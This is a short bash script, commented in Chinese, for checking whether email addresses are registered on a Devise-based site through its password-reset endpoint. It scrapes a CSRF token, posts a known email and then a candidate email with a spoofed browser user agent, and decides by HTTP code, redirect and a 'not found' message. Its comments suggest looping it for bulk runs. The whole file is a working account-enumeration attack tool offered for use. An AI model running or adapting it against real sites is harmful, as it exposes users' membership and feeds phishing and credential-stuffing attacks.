#!/usr/bin/env bash
# Devise /users/password 邮箱存在性枚举（单发版，批量自己套循环 + 限速）
# 用法: HOST=cms.example.org KNOWN=me@example.org CAND=nobody@example.org ./devise-enum.sh
set -u
HOST=${HOST:?}; KNOWN=${KNOWN:?}; CAND=${CAND:?}
UA=${UA:-"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36"}
CJ=$(mktemp); PAGE=$(mktemp)

get_token() {
  curl -sk -A "$UA" -c "$CJ" "https://$HOST/users/password/new" -o "$PAGE"
  sed -n 's/.*name="authenticity_token" value="\([^"]*\)".*/\1/p' "$PAGE" | head -1
}

post() { # $1=email  -> 输出 "code|location|not_found=N"
  local token; token=$(get_token)
  local out
  out=$(curl -sk -A "$UA" -b "$CJ" -c "$CJ" -D - -o "$PAGE" \
        -H 'Content-Type: application/x-www-form-urlencoded' \
        --data-urlencode "authenticity_token=$token" \
        --data-urlencode "user[email]=$1" \
        "https://$HOST/users/password" -w '\n__CODE__%{http_code}')
  local code; code=$(printf '%s' "$out" | sed -n 's/.*__CODE__//p')
  local loc;  loc=$(printf '%s' "$out" | tr -d '\r' | sed -n 's/^[Ll]ocation: //p')
  local nf=0; grep -qi 'help-block[^>]*>[^<]*not found' "$PAGE" && nf=1
  printf '%s|%s|not_found=%s' "$code" "${loc:-none}" "$nf"
}

echo "[*] 阳性对照 $KNOWN : $(post "$KNOWN")"
sleep 2
echo "[*] 待判邮箱 $CAND : $(post "$CAND")"
# 判据: 302 + Location 含 /users/sign_in            => 已注册
#       200 + not_found=1（help-block "not found"）=> 未注册
rm -f "$CJ" "$PAGE"
